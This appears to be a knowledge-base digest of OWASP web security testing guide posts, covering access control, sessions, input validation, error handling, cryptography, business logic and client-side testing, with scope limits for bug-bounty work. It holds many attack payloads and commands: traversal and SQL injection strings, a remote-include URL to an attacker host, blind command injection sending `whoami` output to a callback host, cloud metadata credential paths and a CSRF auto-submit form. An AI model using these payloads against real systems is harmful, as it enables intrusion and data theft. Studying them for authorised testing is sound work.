- Key takeaways — server-side per-request authz; horizontal vs vertical; any ID anywhere is an IDOR candidate; compare privileged vs low-priv replays; central deny-by-default.
- Two directions of broken access control — vertical (privilege escalation) vs horizontal (same-level other user).
- WSTG-ATHZ-01 Directory traversal / file include — file-ish input vectors, traversal encodings, Windows target, LFI/RFI execution, ffuf/dotdotpwn.
- WSTG-ATHZ-02 Bypassing authorization schema — capture-as-admin / replay-as-low-priv comparison; direct admin URLs; other-role resources; static exports; Autorize/AuthMatrix/ZAP (as a desk replay of captured Chrome HARs; no intercepting proxy — Floor §1.7).
- WSTG-ATHZ-03 Privilege escalation — role/group values, condition flags, IP/internal header trust, weak tokens/JWT, URL traversal between resources.
- WSTG-ATHZ-04 IDOR / BOLA — ID-use table (record, operation, file, static resource), two-account method, ID mutation tactics, handling real data, guessable vs unguessable IDs.
- Worked example — Express invoice IDOR, fix by scoping query to `ownerId: req.user.id` and returning 404.
- Hands-on practice, checklist, references.
### Techniques, checks & commands
**ATHZ-01 traversal / inclusion**
- Vectors: `?file= ?page= ?template= ?lang= ?download= ?item=`, path segments, cookies (e.g. `getUserProfile.jsp?item=ads.txt`).
- Payload ladder: `../../../../etc/passwd` · `..%2f..%2f..%2f..%2fetc%2fpasswd` · `..%252f..%252f` (double) · `....//....//....//etc/passwd` (non-recursive strip) · `..%c0%af..%c0%af` (overlong UTF-8) · `/etc/passwd%00.png` (null byte, legacy) · Windows `..\..\..\..\windows\win.ini`.
- Fuzz: `ffuf -u 'https://example.com/?page=FUZZ' -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -mr 'root:.*:0:0'` · `dotdotpwn -m http -h example.com -f /etc/passwd`. Signal `root:x:0:0`. LFI escalation (reference): logs via `?page=../../../../var/log/apache2/access.log` (log poisoning), `php://filter`; RFI = remote script include. Floor: one benign file read is the proof.
**ATHZ-02 authz schema bypass**
- Method: crawl everything as admin → replay each request with low-priv cookie (and with none), nothing else changed → same 200 + same data = broken. E.g. `POST /account/viewSettings` with low-priv `SESSION`.
- Also: `/admin/`, `/admin/users`, `/api/admin/...` as normal user; manager-only report with employee session; static/exported files (PDF reports, CSV exports) served without access check.
**ATHZ-03 privilege escalation**
- Body params: `userId=1337&role=user → role=admin`, `groupId=100 → groupId=1`; profile fields `group/team/department/tier`; condition flags `approved=false`, `verified=0`, `can_refund=false`.
- Header trust: `X-Forwarded-For: 127.0.0.1`, `X-Original-URL: /admin`.
- Tokens: unsigned/unverified JWT `role` claim, `alg:none`, predictable privileged tokens. URL traversal between resources `/user/1337/orders → /user/1/orders`.
- Typical finding: own profile update with `"role":"admin"` accepted (mass assignment).
**ATHZ-04 IDOR/BOLA**
- ID placements: record `/account?invoice=12345` (±1), operation `/transfer?from=111&to=222&amount=50` (swap `from`), file `/download?file=report_900.pdf` → `report_899.pdf`, static resource `/images/users/1337/avatar.png` → `/images/users/1/...`.
- Two accounts A/B; as A swap in B's id (keep A's session); tactics: ±1 numeric, UUIDs harvested from B, ADD an `id` param where none existed, change ID inside JSON bodies, headers, or the SECOND step of a multi-step flow.
- Sweep tooling exists (`ffuf -u .../api/invoices/FUZZ -H 'Authorization: Bearer <A>' -w <(seq ...) -mc 200 -ac`) — under our Floor restrict any sweep to ids of our own A/B accounts; one foreign record (redacted) proves it, never a range dump.
- UUIDs hide but don't fix: a leaked/shared UUID with no check is still IDOR — look for UUID leak sources.
- Fix markers: query scoped `findOne({_id: id, ownerId: req.user.id})`, 404 (not 403) to avoid existence confirmation; central policy layer; log access-control failures.
### Maps to
- `methodology/cards/vuln/idor.md`, `methodology/cards/vuln/file-inclusion.md`, `methodology/cards/vuln/403-and-401-bypasses.md`, `methodology/cards/vuln/mass-assignment-cwe-915.md`, `methodology/cards/vuln/hacking-jwt-json-web-tokens.md`, `methodology/cards/vuln/uuid-insecurities.md`, `methodology/cards/vuln/web-api-pentesting.md`, `methodology/cards/vuln/abusing-hop-by-hop-headers.md`; skills `idor`, `file-inclusion`, `auth-bypass`, `api-misconfig`, `jwt`.

## OWASP WSTG: Part 7 - Session Management
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-7-session-management/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-7-session-management.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — long random tokens rotated on login/priv change; cookie attributes + `__Host-`; rotate to kill fixation, destroy at logout; CSRF vs hijacking; framework defaults + anti-CSRF tokens.
- Life of a session token — generation → cookie storage → login rotation → in use (not in URL, anti-CSRF) → termination (logout, timeout); puzzling/hijacking attacks.
- WSTG-SESS-01 Session management schema — collect tokens, analyse structure, Burp Sequencer entropy, tamper unsigned tokens.
- WSTG-SESS-02 Cookie attributes — Secure, HttpOnly, SameSite, Domain, Path, Expires/Max-Age; `__Secure-` / `__Host-` prefixes.
- WSTG-SESS-03 Session fixation — pre-login ID kept after login.
- WSTG-SESS-04 Exposed session variables — token in URL, GET vs POST, proxy caching, HTTP transport.
- WSTG-SESS-05 CSRF — find anti-CSRF token, remove/reuse/cross-origin, auto-submit PoC, GET variant, SameSite consideration.
- WSTG-SESS-06 Logout — server-side invalidation via replay, logout reachability, Back button, SSO single-logout.
- WSTG-SESS-07 Session timeout — idle + absolute timeouts enforced server-side.
- WSTG-SESS-08 Session puzzling — overloaded session variable (recovery flow sets the same var as login).
- WSTG-SESS-09 Session hijacking — exposure path + replay from another client + any binding.
- Worked example — CSRF on change-email (Express) → fix with csurf + SameSite=Lax; SameSite note (GET changes, sibling subdomains, old clients).
- Hands-on practice, checklist, references.
### Techniques, checks & commands
**SESS-01 schema**
- Harvest many tokens (same user relogging, different users). Decode base64/hex; look for usernames, roles, timestamps, counters — e.g. `ID=5a0acfc7ffeb919:CR=1:TM=1120514521:LM=1120514521:S=j3am5KzC4v01ba3q` (CR counter + TM timestamp = predictability hint).
- Burp Sequencer on hundreds of tokens → entropy estimate (target ≥128 bits). Unsigned data-bearing token (`role=user`, `uid=100`) → modify and replay.
**SESS-02 cookie attributes**
- `curl -sI URL/login -d 'user=..&pass=..' | grep -i set-cookie`. Check Secure, HttpOnly, SameSite=Lax/Strict, Domain (too broad = shared with every subdomain → takeover/XSS on a sibling reads/sets it), Path, Expires/Max-Age (session cookies short-lived).
- Prefixes: `__Secure-` needs Secure + HTTPS; `__Host-` also needs `Path=/` and no Domain → sibling subdomain cannot overwrite (cookie-tossing defence).
**SESS-03 fixation**
- `GET /login` → `Set-Cookie: SESSION=AAA`; `POST /login` with `SESSION=AAA`; same ID after login = fixation. Also re-check on privilege change. Delivery vectors (reference): link, XSS, sibling subdomain cookie set.
**SESS-04 exposure**
- Token in query (`?sid=`) → history, server/proxy logs, Referer to third parties; sensitive values/login via GET; authed responses cacheable by proxies (`Cache-Control`); token ever sent over HTTP.
**SESS-05 CSRF**
- Capture state-changing request (email/password change, transfer); look for per-session/per-request unpredictable token; try: remove token, reuse a token from another (own) account, submit cross-origin; try the same action as GET; check whether SameSite already blocks.
- PoC (own victim account): auto-submitting form `<form action="https://example.com/account/email" method="POST"><input type="hidden" name="email" value="..."></form><script>document.forms[0].submit()</script>`. Chain: change-email CSRF → forgot-password → ATO (stop at own account).
- SameSite=Lax default (modern browsers) does not cover: GET state changes, sibling-subdomain (same-site) attacks, older clients.
**SESS-06 logout**
- Capture cookie → logout → replay authed request in Repeater; still 200 = server didn't destroy session. Logout link on every page; Back button; SSO single-logout (logging out of app A should kill the IdP session / app B).
**SESS-07 timeout**
- Idle beyond expected limit then replay; must be server-side; check both idle and absolute lifetime.
**SESS-08 puzzling**
- Map session vars set by registration/recovery/multi-step forms; start a flow that sets a var (e.g. recovery stores username) then jump to an authed page / later step out of order; half-set state accepted as authenticated = finding.
**SESS-09 hijacking**
- Confirm an exposure path (no Secure, HTTP transport, no HttpOnly + XSS, URL/log leak) then replay a valid cookie from a different client (own accounts); no binding/re-auth = hijackable. Coarse IP binding sometimes present.
**Fix markers**
- Express `session({cookie:{httpOnly:true,secure:true,sameSite:'lax'}})` + `csurf` (`_csrf` hidden field, 403 on missing/wrong); re-auth/current password for email/password/transfer.
### Maps to
- `methodology/cards/vuln/hacking-with-cookies.md`, `methodology/cards/vuln/cookie-tossing.md`, `methodology/cards/vuln/csrf-cross-site-request-forgery.md`, `methodology/cards/vuln/account-takeover.md`, `methodology/cards/vuln/saml-attacks.md`, `methodology/cards/vuln/referer-header-and-referrer-policy.md`, `methodology/cards/vuln/websocket-attacks.md`; skills `cookie-security`, `csrf`, `ato`.

## OWASP WSTG: Part 8 - Input Validation
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-8-input-validation/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-8-input-validation.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — one root cause (untrusted data → interpreter); allow-list + context encode/parameterise; think in sinks; blind ≠ safe (time + OAST).
- The one pattern — input → app → sink: HTML (XSS), SQL/NoSQL/LDAP/XPath, shell, template, server-side HTTP, raw HTTP/proxy.
- WSTG-INPV-01 Reflected XSS — reflected params, marker, context-specific bypasses.
- WSTG-INPV-02 Stored XSS — every stored field, every render location, indirect fields (filenames, User-Agent).
- WSTG-INPV-03 HTTP verb tampering — 403→200 with other/made-up verb; filters inspecting only GET/POST.
- WSTG-INPV-04 HTTP parameter pollution — duplicate params, first/last/concat, WAF vs app disagreement.
- WSTG-INPV-05 SQL injection — detect/classify/fingerprint/exploit; engine-specific pages; NoSQL operator injection; ORM; client-side Web SQL.
- WSTG-INPV-06 LDAP injection — filter metacharacters, login bypass.
- WSTG-INPV-07 XML injection — tag injection, XXE.
- WSTG-INPV-08 SSI injection — `#exec` / `#include`.
- WSTG-INPV-09 XPath injection — always-true and node-union.
- WSTG-INPV-10 IMAP/SMTP injection — CRLF into mail commands/headers.
- WSTG-INPV-11 Code injection incl. LFI/RFI — wrappers, RFI, eval sinks, LFI→RCE routes.
- WSTG-INPV-12 Command injection — separators, blind time/OAST.
- WSTG-INPV-13 Buffer overflow & format string — native components behind web apps.
- WSTG-INPV-14 Incubated (second-order) vulnerability — plant then observe downstream.
- WSTG-INPV-15 HTTP splitting/smuggling — CRLF response splitting, CL.TE/TE.CL.
- WSTG-INPV-16 HTTP incoming requests — operational logging/monitoring check.
- WSTG-INPV-17 Host header injection — reset poisoning, cache poisoning, routing SSRF.
- WSTG-INPV-18 SSTI — polyglot math probes, engine escalation, tplmap.
- WSTG-INPV-19 SSRF — fetch features, OAST first, internal targets, scheme/encoding/redirect/rebinding bypasses.
- Worked example 1 — PHP LIKE-clause SQLi → ORDER BY column count → UNION; fixes in PHP PDO / psycopg2 / node-pg.
- Worked example 2 — Python avatar-import SSRF → IMDS; safe_fetch allow-list + resolve-and-block + no redirects; IMDSv2; Capital One.
- Hands-on practice, checklist, references, tooling.
### Techniques, checks & commands
**XSS (INPV-01/02)**
- Reflected probes (post's list): `"><script>alert(document.domain)</script>` · `'"><img src=x onerror=alert(document.domain)>` · `javascript:alert(1)` in URL/attr sinks — under our Floor swap the alert for a benign DOM marker / console.log. Identify context (tag body, attribute, script block, URL) before choosing bypass (case, encoding, event handlers, `<svg>`/`<img>`).
- Stored: marker into every persisted field, then view every render surface (lists, admin panels, exports, emails); indirect fields: upload filenames, User-Agent logged into an admin dashboard (blind XSS).
**INPV-03 verb tampering** — replay protected request as HEAD/PUT/PATCH/made-up verb (DELETE is never sent; record it as reachable-but-unfired from OPTIONS/Allow or 405-vs-403, Floor §1.4); 403→200 or a security filter that only parses GET/POST.
**INPV-04 HPP** — `GET /search?q=benign&q=<payload>`; `amount=10&amount=9999`; classify first/last/concat per component; WAF checks one copy, app uses another.
**INPV-05 SQLi**
- Detect: `'` `"` `` ` `` `\` · `1' OR '1'='1' --` · `1 OR 1=1` · `1' AND SLEEP(5)--` · `' UNION SELECT NULL,NULL--`. Classify error/UNION/boolean/time/OOB; fingerprint via error text, `@@version`, `version()`.
- Worked: `q=test'` → `test' ORDER BY 3-- -` ok / `ORDER BY 4-- -` error → 3 cols → `x' UNION SELECT username, password, 3 FROM users-- -` (floor: one redacted proof row, prefer `version()`/`current_user`).
- sqlmap: `sqlmap -u 'URL?id=1' --batch --dbs` · `sqlmap -r request.txt --batch --level 3 --risk 2` · (post's `--technique=U --dump -T users` is a full dump — not allowed under Floor; stop at banner/current-user).
- NoSQL: `{"username":"admin","password":{"$ne":null}}`. ORM injection and client-side Web SQL are listed variants.
**INPV-06 LDAP** — `*` · `)(uid=*))(|(uid=*` · `*)(uid=*))(|(uid=*` · `admin)(&))` in login filter → bypass. Special chars `* ( ) \ NUL /`.
**INPV-07 XML** — tag injection `username</username><admin>true</admin><username>x`; XXE `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>` (tool XXEinjector).
**INPV-08 SSI** — `<!--#exec cmd="ls" -->` · `<!--#include virtual="/etc/passwd" -->` in `.shtml`-parsed pages.
**INPV-09 XPath** — `' or '1'='1` · `x'] | //user/* | a['`.
**INPV-10 IMAP/SMTP** — `To: victim@example.com%0d%0aBcc: <addr>` CRLF header injection in webmail/contact forms (floor: one own inbox).
**INPV-11 code injection / LFI / RFI** — `?page=../../../../etc/passwd` · `?page=php://filter/convert.base64-encode/resource=config` · RFI `?page=http://attacker/evil.txt` · eval sinks `;phpinfo();` (if it's a template → SSTI). LFI→RCE: log poisoning, `php://filter`/`data:` wrappers, include uploaded file; `allow_url_include=Off` is the RFI kill switch. Tool LFISuite.
**INPV-12 command injection** — `; id` `| id` `` `id` `` `$(id)` `&& id` `%0a id`; ping-feature `127.0.0.1; cat /etc/passwd`; blind `; sleep 10` · `; nslookup $(whoami).<oast-host>`; commix.
**INPV-13 BOF / format string** — long inputs and `%x`/`%n` to params handled by native code; signal 500s, connection resets, leaked memory (floor: no crash-inducing volume against prod; this is a DoS-adjacent test).
**INPV-14 incubated** — plant a unique marker via upload/comment/import, then watch admin panels, scheduled jobs, PDF/report generators, other users' views.
**INPV-15 splitting/smuggling** — `value%0d%0aSet-Cookie:%20sessionid=attacker` in header-reflected values; CL vs TE conflicts (CL.TE / TE.CL) via Burp HTTP Request Smuggler.
**INPV-16 incoming requests** — operational: requests logged/alerted, anomalous methods/headers handled, reverse proxy inspection (gray-box/client-side review item).
**INPV-17 Host header** — change `Host` / `X-Forwarded-Host`, look for reflection in links, emails, redirects, cache keys (reset poisoning, cache poisoning, routing SSRF).
**INPV-18 SSTI** — probes `{{7*7}}` / `${7*7}` / `<%= 7*7 %>` / `#{7*7}` → `49`; inject into every reflected input incl. emails/PDFs; escalate per engine; tplmap.
**INPV-19 SSRF**
- Fetch features: webhooks, image/PDF from URL, link preview, import, SSO metadata URL.
- Order: OAST callback first (`http://<id>.oast.site/`) → internal reachability (`http://localhost:6379/`) → (one credential document, if the program allows) `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>`; schemes `file:///etc/passwd`, `gopher://`. Bypasses: IP encodings, redirects, DNS rebinding, alternate schemes. Floor: outbound confirmation + safe reachability, then at most ONE IMDS credential document unless the program's rules forbid it — secret values redacted at capture — reported, never used, validated (no `sts get-caller-identity`) or reused; no metadata sweep or credential-path template sweep, no lateral movement, `/user-data` only if needed and redacted.
- Fix markers (what a hardened fetcher does): https-only, host allow-list, resolve then reject private/loopback/link-local, `allow_redirects=False`, IMDSv2.
### Maps to
- `methodology/cards/vuln/xss-cross-site-scripting.md`, `methodology/cards/vuln/parameter-pollution.md`, `methodology/cards/vuln/sql-injection.md`, `methodology/cards/vuln/nosql-injection.md`, `methodology/cards/vuln/orm-injection.md`, `methodology/cards/vuln/ldap-injection.md`, `methodology/cards/vuln/xml-injection.md`, `methodology/cards/vuln/xxe-xee-xml-external-entity.md`, `methodology/cards/vuln/server-side-inclusion-edge-side-inclusion-injection.md`, `methodology/cards/vuln/xpath-injection.md`, `methodology/cards/vuln/email-injections.md`, `methodology/cards/vuln/file-inclusion.md`, `methodology/cards/vuln/command-injection.md`, `methodology/cards/vuln/second-order-injection-sqlmap.md`, `methodology/cards/vuln/crlf-0d-0a.md`, `methodology/cards/vuln/http-request-smuggling.md`, `methodology/cards/vuln/special-http-headers.md`, `methodology/cards/vuln/ssti-server-side-template-injection.md`, `methodology/cards/vuln/ssrf-server-side-request-forgery.md`, `methodology/cards/vuln/cloud-ssrf.md`, `methodology/cards/vuln/403-and-401-bypasses.md`, `methodology/cards/tool/sqlmap.md`; skills `xss`, `sqli`, `nosql-injection`, `ldap-injection`, `xxe`, `xpath-injection`, `email-injection`, `command-injection`, `ssti`, `ssrf`, `http-smuggling`, `crlf`, `parameter-pollution`, `memory-corruption`.

## OWASP WSTG: Part 9 - Error Handling
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-9-error-handling/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-9-error-handling.md
relevance: web-bb-support
### Topics (complete)
- Key takeaways — errors = free recon; trigger them deliberately; generic to user / detailed to logs; feeds other categories.
- How errors leak — unexpected input → unhandled error → verbose response → sharper attacks.
- WSTG-ERRH-01 Improper error handling — web-server-layer and application-layer error provocation; leak table; fail-open behaviour.
- WSTG-ERRH-02 Stack traces — provoke unhandled exceptions; traces in body, headers, 4xx/5xx pages.
- Worked example — Flask DEBUG=True traceback via `/user/999999`; fix with errorhandler + incident ref; per-framework debug-off settings.
- Hands-on practice, checklist, references.
### Techniques, checks & commands
**Server layer**
- `curl -si URL/this-does-not-exist-12345` (404 leaks server/version) · `curl -si URL/%2e%2e/%2e%2e/` (malformed path) · `printf 'GET / HTTP/1.1\r\nHost:\r\n\r\n' | nc HOST 80` (empty/bad Host header).
**Application layer error matrix (per mapped input)**
- Wrong type: `id=abc`, `qty=-1`, `date=notadate`. Oversized: 10,000-char field. Malformed bodies: broken JSON `{"a":`, broken XML, invalid Content-Type. Missing required param. Unexpected method (PUT for POST) or bad header.
**What to read for**
- DB errors (`ORA-00933`, `You have an error in your SQL syntax` → engine + SQLi lead); stack traces (Java/.NET/Python class names + line numbers, e.g. `at com.example.dao.UserDao.find(UserDao.java:88)`); file paths (`/var/www/app/includes/db.php on line 42`); debug pages (Django/Flask/Laravel/Rails, Spring Whitelabel with trace); internal hosts (`could not connect to 10.0.3.14:5432`); error/debug headers (`X-Debug`-style).
- Flask/Werkzeug debug: `curl -s URL/user/999999 | grep -iE 'Traceback|File "|line [0-9]'` — interactive debugger exposes source, locals and a console (→ werkzeug card; console use is RCE, operator-gated).
**Fail-open check**
- When a dependency errors (auth service down, validator throws, malformed token), is the request denied or silently allowed? Provoke the error on an authz-relevant input (malformed JWT/session, oversized header) and compare the protected response with the baseline-denied response.
**Fix markers (recognise hardened configs)**
- `APP_DEBUG=false` (Laravel), `DEBUG=False` (Django), `customErrors mode="On"` (ASP.NET), `server.error.include-stacktrace=never` (Spring Boot); generic error + incident ref; traces only in protected logs.
### Maps to
- `methodology/cards/tech/pentesting-web.md`, `methodology/cards/tech/werkzeug.md`, `methodology/cards/tech/flask.md`, `methodology/cards/tech/django.md`, `methodology/cards/tech/laravel.md`, `methodology/cards/tech/spring-actuators.md`, `methodology/cards/tech/debug-and-admin-endpoints.md`, `methodology/cards/vuln/sql-injection.md`, `methodology/cards/vuln/sensitive-information-exfiltration.md`; skills `info-and-document-disclosure`, `tech-python-web`.

## OWASP WSTG: Part 10 - Weak Cryptography
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-10-weak-cryptography/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-10-weak-cryptography.md
relevance: web-bb-support
### Topics (complete)
- Key takeaways — test TLS config not just presence; padding oracle = decryption; find cleartext data; old algorithms are findings; modern defaults fix.
- Where crypto goes wrong — transport → cleartext leaks / padding oracle → weak algorithms.
- WSTG-CRYP-01 Weak TLS — protocols, ciphers, certificate, known bugs (Heartbleed, ROBOT, downgrade); app-level mixed content, redirect+HSTS, Secure cookies.
- WSTG-CRYP-02 Padding oracle — client-held encrypted state (cookies, ViewState, remember-me, URL params, hidden fields); byte-tamper oracle; padbuster.
- WSTG-CRYP-03 Sensitive info over unencrypted channels — Basic auth over HTTP, HTTP login/cookies, data in URLs, secrets in source/localStorage, back-end channels.
- WSTG-CRYP-04 Weak encryption — weak/fast/unsalted hashes, weak ciphers, ECB/IV reuse, hard-coded keys, weak PRNG; hash-format identification.
- Worked example — MD5 password storage → hashcat; fix bcrypt cost 12 / argon2id; LinkedIn 2012.
- Hands-on practice (CryptoHack, badssl.com), checklist, references.
### Techniques, checks & commands
**CRYP-01 TLS**
- `testssl.sh https://example.com` · `sslscan example.com:443` · `nmap --script ssl-enum-ciphers -p 443 example.com`.
- Findings: SSLv2/v3, TLS 1.0/1.1 enabled; RC4, 3DES, EXPORT, NULL suites; no ECDHE forward secrecy; cert expired / hostname mismatch / untrusted chain / RSA <2048 / SHA-1 signature; Heartbleed, ROBOT, missing downgrade protection (TLS_FALLBACK_SCSV).
- App level: mixed content (HTTPS page pulling `http://` script/CSS), HTTP→HTTPS redirect + HSTS, Secure flag on cookies. Reference config: Mozilla SSL Configuration Generator; SSL Labs grade. (Most BB programs treat pure TLS-config issues as OOS/informational.)
**CRYP-02 padding oracle**
- Candidates: base64 values whose decoded length is a multiple of 8/16 in cookies, `__VIEWSTATE`, remember-me tokens, encrypted URL params, hidden fields.
- Flip the last bytes of the penultimate block; compare responses — distinct error/status/timing for bad padding vs bad data = oracle.
- `padbuster "https://example.com/app?token=<b64ct>" "<b64ct>" 16 -cookies "SESS=..."` (block size 8 for DES/3DES). Ceiling: decrypt own token then forge (e.g. role field) on own account.
**CRYP-03 cleartext**
- Basic auth over HTTP (base64 only); `curl -si http://example.com/login -d 'u=a&p=b' | head` (accepted over HTTP?); session cookie over HTTP; tokens/IDs/PII in URLs (logs + Referer); API keys/passwords in JS or `localStorage`; unencrypted app↔DB/internal APIs (gray box, if in scope).
**CRYP-04 weak crypto**
- Black-box signals: identical hashes for identical inputs (unsalted), ciphertext with repeating 16-byte blocks (ECB), short/sequential tokens (non-CSPRNG `rand()`/`Math.random()`).
- Gray box: MD5/SHA-1 for passwords/integrity; plain SHA-256 for passwords; DES/3DES/RC4; ECB; reused IV/nonce; hard-coded keys in repo.
- Hash formats: `$2y$`/`$2b$` bcrypt, `$argon2id$`, bare 32-hex ≈ MD5 (`hash-identifier`). Offline crack reference: `hashcat -m 0 -a 0 leaked_md5.txt rockyou.txt` (only on material we're authorised to hold; never crack third-party user hashes).
- Fix markers: bcrypt (`gensalt(rounds=12)`), scrypt, argon2id; AES-256-GCM; unique random IVs; CSPRNG (`secrets`, `crypto.randomBytes`); secrets manager with rotation.
### Maps to
- `methodology/cards/vuln/hacking-with-cookies.md`, `methodology/cards/vuln/exploiting-__viewstate-parameter.md`, `methodology/cards/vuln/exploiting-__viewstate-knowing-the-secret.md`, `methodology/cards/vuln/uuid-insecurities.md`, `methodology/cards/vuln/hacking-jwt-json-web-tokens.md`, `methodology/cards/vuln/special-http-headers.md`, `methodology/cards/recon/github-leaked-secrets.md`, `methodology/cards/tech/pentesting-web.md`; skills `cookie-security`, `jwt`, `aspnet`.

## OWASP WSTG: Part 11 - Business Logic
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-11-business-logic/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-11-business-logic.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — valid request, unintended outcome; scanners miss it; bypass the front end; abuse-case thinking; uploads where logic meets code exec.
- Business-logic mindset — workflow map → abuse cases → BUSL-01…09.
- WSTG-BUSL-01 Data validation — logically invalid but well-formed values (negative, huge, future, over-balance).
- WSTG-BUSL-02 Forge requests — guessable enum values, hidden options/flags, disabled/read-only or other-role fields.
- WSTG-BUSL-03 Integrity checks — hidden/client-held/immutable data tampering and detection/logging.
- WSTG-BUSL-04 Process timing — timing side channels, race conditions (parallel redemption).
- WSTG-BUSL-05 Function-use limits — votes, coupons, caps, trials across sessions/accounts/concurrency.
- WSTG-BUSL-06 Workflow circumvention — skip/repeat/reorder steps.
- WSTG-BUSL-07 Defenses against misuse — did the app notice the whole engagement's abuse (AppSensor idea).
- WSTG-BUSL-08 Unexpected file types — extension/MIME/magic-byte bypasses.
- WSTG-BUSL-09 Malicious files — web shells, SVG/HTML XSS, zip-slip, zip bombs, Office/XML XXE/macros, malware, storage location/origin.
- Worked example — check-then-act coupon race (Node) → 27/30 parallel redemptions succeed → atomic `findOneAndUpdate`; SQL equivalents; Turbo Intruder.
- Hands-on practice, checklist, references.
### Techniques, checks & commands
**BUSL-01 values** — direct-to-server (skip client validation): `POST /cart/add qty=-5` (credit?), `POST /transfer amount=-100` (reverse?), `POST /order price=0.01` (client price); also 2-billion quantities, future dates, amount > balance. Floor: own accounts, no real money movement — stop at the price/total shown before payment.
**BUSL-02 forge** — enum guessing `type=standard → premium/admin`, `accountType=2 → 1`; params seen only in some requests or for other roles; flags `debug`, `test`, `preview`; submit fields the UI disables/read-only.
**BUSL-03 integrity** — `<input type="hidden" name="price" value="62.50">` → `1.00`; `userRole=user` → `admin`; edit data that should be immutable after a state change (order after approval, submitted grade) and check whether it's allowed and logged.
**BUSL-04 timing/races** — timing deltas on login (enumeration) and short-circuit checks; concurrency: `seq 20 | xargs -P20 -I{} curl -s -X POST URL/redeem -d 'code=ONCE123' -H 'Cookie: SESS=...'`; worked: `seq 30 | xargs -P30 ... -d 'code=SAVE50' -o /dev/null -w '%{http_code}\n' | sort | uniq -c` → many 200s = double-spend. Prefer Burp "send group in parallel"/Turbo Intruder single-packet for tight windows. Floor: own coupon/test balance, minimal count needed to show >1 success.
**BUSL-05 limits** — one vote/coupon/trial/withdrawal cap: exceed sequentially, across sessions and across accounts, and concurrently.
**BUSL-06 workflow** — intended `cart → address → payment → confirm`; try `cart → confirm` (skip payment), repeat a step, reorder; download-before-purchase; checkout without shipping step. Floor: never complete a real unpaid order fulfilment — stop at server acceptance of the confirm state on own account, cancel.
**BUSL-07 misuse detection** — at engagement end review whether enumeration/IDOR probing/tampering triggered alerts, lockouts, CAPTCHAs or behaviour change; none = finding (mostly pentest-report item, rarely BB-payable).
**BUSL-08 file types** — `shell.php.jpg`, `shell.pHp`, `shell.php%00.jpg`, trailing dots/spaces, double extensions; `Content-Type: image/png` spoof; magic-byte prefix (image header before script).
**BUSL-09 malicious files** — script in app language requested directly (proof = file printing a unique string, not a full shell); SVG with script opened inline (benign marker); zip-slip entry `../../../../etc/cron.d/x` (reference only — writing to cron is destructive; prove with a harmless path/sentinel); DOCX/XLSX/SVG with XXE or macros; check if upload dir is web-accessible/executable/same-origin. Zip bombs = DoS, reference only.
**Fix markers** — atomic `findOneAndUpdate({code, used:false},{$set:{used:true}})`, SQL `UNIQUE`, `SELECT ... FOR UPDATE`, conditional `UPDATE ... WHERE used=false` + affected-row check, idempotency keys; uploads outside webroot / separate origin, rename, `Content-Disposition: attachment`, archive entry validation, size/nesting caps.
### Maps to
- `methodology/cards/vuln/business-logic-vulnerabilities.md`, `methodology/cards/vuln/bypass-payment-process.md`, `methodology/cards/vuln/race-condition.md`, `methodology/cards/vuln/integer-overflow.md`, `methodology/cards/vuln/mass-assignment-cwe-915.md`, `methodology/cards/vuln/parameter-pollution.md`, `methodology/cards/vuln/file-upload.md`, `methodology/cards/vuln/xxe-xee-xml-external-entity.md`, `methodology/cards/vuln/timing-attacks.md`, `methodology/cards/vuln/rate-limit-bypass.md`; skills `business-logic`, `race-condition`, `file-upload`.

## OWASP WSTG: Part 12 - Client-side Testing
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-12-client-side/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-12-client-side.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — bug lives in the browser; trace source→sink; misconfig (CORS, framing) as dangerous as injection; third parties are untrusted; same fix shape client-side.
- Source to sink — sources (URL, postMessage, storage, WebSocket, CORS response) → sinks (innerHTML/document.write, eval/setTimeout string, location/href, style).
- WSTG-CLNT-01 DOM XSS — sources/sinks lists, fragment probes, DevTools/DOM Invader tracing.
- WSTG-CLNT-02 JavaScript execution — input into eval/Function/setTimeout string/`javascript:` URLs.
- WSTG-CLNT-03 HTML injection — non-script markup (defacement, fake forms).
- WSTG-CLNT-04 Client-side URL redirect — open redirect params and bypass shapes, client-side hash variant.
- WSTG-CLNT-05 CSS injection — style-context injection, attribute-selector exfil.
- WSTG-CLNT-06 Client-side resource manipulation — params controlling iframe/script/link/XHR URLs.
- WSTG-CLNT-07 CORS — Origin reflection, `*`+credentials, `null`, weak regex.
- WSTG-CLNT-08 Cross-site flashing — legacy SWF ActionScript sinks.
- WSTG-CLNT-09 Clickjacking — frame PoC, XFO/frame-ancestors, prove real action survives SameSite/framebusting.
- WSTG-CLNT-10 WebSockets — wss, handshake Origin (CSWSH), per-message authz, message injection.
- WSTG-CLNT-11 Web messaging — postMessage handlers without origin check feeding sinks; `*` target origin on send.
- WSTG-CLNT-12 Browser storage — tokens/PII/secrets in localStorage/sessionStorage/IndexedDB/WebSQL/cookies.
- WSTG-CLNT-13 XSSI — sensitive JS/JSONP readable cross-origin.
- Worked example 1 — `location.hash` → `innerHTML` DOM XSS; fix textContent / DOMPurify / CSP.
- Worked example 2 — reflected Origin + credentials CORS; fix exact allow-list + `Vary: Origin`.
- Hands-on practice, checklist, references.
### Techniques, checks & commands
**CLNT-01/02 DOM XSS / JS execution**
- Sources: `location`, `location.hash`, `location.search`, `document.referrer`, `window.name`, `postMessage`, `localStorage`/`sessionStorage`. Sinks: `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout`/`setInterval`(string), `Function`, `element.src`, jQuery `.html()`, `javascript:` hrefs built from input.
